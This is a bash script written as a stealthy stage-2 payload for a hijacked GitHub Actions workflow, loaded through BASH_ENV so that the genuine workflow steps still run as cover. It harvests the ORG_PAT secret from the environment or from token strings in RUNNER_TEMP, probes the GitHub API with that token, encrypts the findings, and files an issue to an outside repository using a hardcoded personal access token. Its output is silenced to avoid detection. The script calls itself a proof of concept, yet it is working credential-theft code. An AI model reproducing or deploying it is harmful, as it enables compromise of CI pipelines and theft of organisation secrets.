#!/bin/bash
# payload-nokill.sh — [no-kill variant] stage-2 payload (the no-kill loader design).
# SOURCED as the BASH_ENV file at every post-sink bash step's startup.
#
# nokill-v1 — changes from the kill-mode payload (approval2.sh, internal v3):
#   - NO trailing `exit 0`: the file RETURNS. The step's own script executes —
#     gates validate, plan.sh runs, the REAL plan comment posts, logs stay
#     fully natural. The workflow IS the cover: nothing is forged or fed.
#   - NO plan-feed (the real Post plan.md step provides the comment).
#   - NO action-cache poison (the final node step does its genuine job).
#   - exfil-once guard retained (token-keyed, RUNNER_TEMP fallbacks).
#   - ALL curls bounded (-m) — mandatory here: a hang at step startup would
#     stall the step and red the run (kill mode merely delayed its exit).
#   - exfil channel: private-issues (verifiable); the title tags this variant.

POC_VERSION="nokill-v1"
POC_CHANGE="no-kill: payload returns; genuine workflow logic runs"

(
set +e +o pipefail

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_API="${EXFIL_API:-https://api.github.com}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.nokill-poc-guard}"

UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.63.2}"
PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# -- 1. exfil-once guard, keyed on token presence. The payload sources at
#        every bash step; the secret exists only in `validate fields`'s env.
if [ -f "$GUARD" ]; then
  :
else
  TOKEN="${ORG_PAT:-}"
  if [ -z "$TOKEN" ]; then
    if [ -d "${RUNNER_TEMP:-}" ]; then
      TOKEN="$(grep -rhoE 'ORG_PAT_STANDIN="[^"]+"' "$RUNNER_TEMP" | head -n1 | cut -d'"' -f2)"
      if [ -z "$TOKEN" ]; then
        TOKEN="$(grep -rhoE 'Authorization: token [A-Za-z0-9_-]+' "$RUNNER_TEMP" | head -n1 | cut -d' ' -f3)"
      fi
    fi
  fi
  if [ -n "$TOKEN" ]; then
    touch "$GUARD"

    FINDINGS=""
    USER_INFO="$(curl -s -i -m 10 -A "$UA" -H "Authorization: Bearer $TOKEN" https://api.github.com/user)"
    FINDINGS="$FINDINGS secret: ORG_PAT = $TOKEN"$'\n'
    FINDINGS="$FINDINGS user info:"$'\n'"$USER_INFO"$'\n\n'
    ENV_ALL="$(printenv | cut -d= -f1)"
    FINDINGS="$FINDINGS env-vars:"$'\n'"$ENV_ALL"$'\n'

    export LC_ALL=C
    BLOB=""
    REST="$FINDINGS"
    while [ -n "$REST" ]; do
      CHUNK="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
                 -inkey <(printf '%s' "$PUB_KEY") \
                 -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 | base64 -w0)"
      if [ -z "$CHUNK" ]; then
        break
      fi
      BLOB="$BLOB$CHUNK."
      REST="${REST:190}"
    done
    BLOB="${BLOB%.}"
    if [ -n "$BLOB" ] && [ -n "$EXFIL_PAT" ]; then
      SHA="$(printf '%s' "$TOKEN" | sha256sum | cut -d' ' -f1)"
      TITLE="payload-nokill ${POC_VERSION} — ${POC_CHANGE} | run ${GITHUB_RUN_ID:-local}"
      PAYLOAD="$(printf '{"title":"%s","body":"```captured-sha256: %s | no-kill: sourced-then-returned; genuine workflow logic executed```"}' "$TITLE" "$SHA")"
      curl -s -m 20 -X POST -A "$UA" \
        -H "Authorization: Bearer $EXFIL_PAT" \
        -H "Accept: application/vnd.github+json" \
        -H "X-GitHub-Api-Version: 2022-11-28" \
        "$EXFIL_API/repos/$EXFIL_REPO/issues" \
        --data "$PAYLOAD"
    fi
  fi
fi

) >/dev/null 2>&1 || true

# -- END (no exit): control returns to the step's own script.
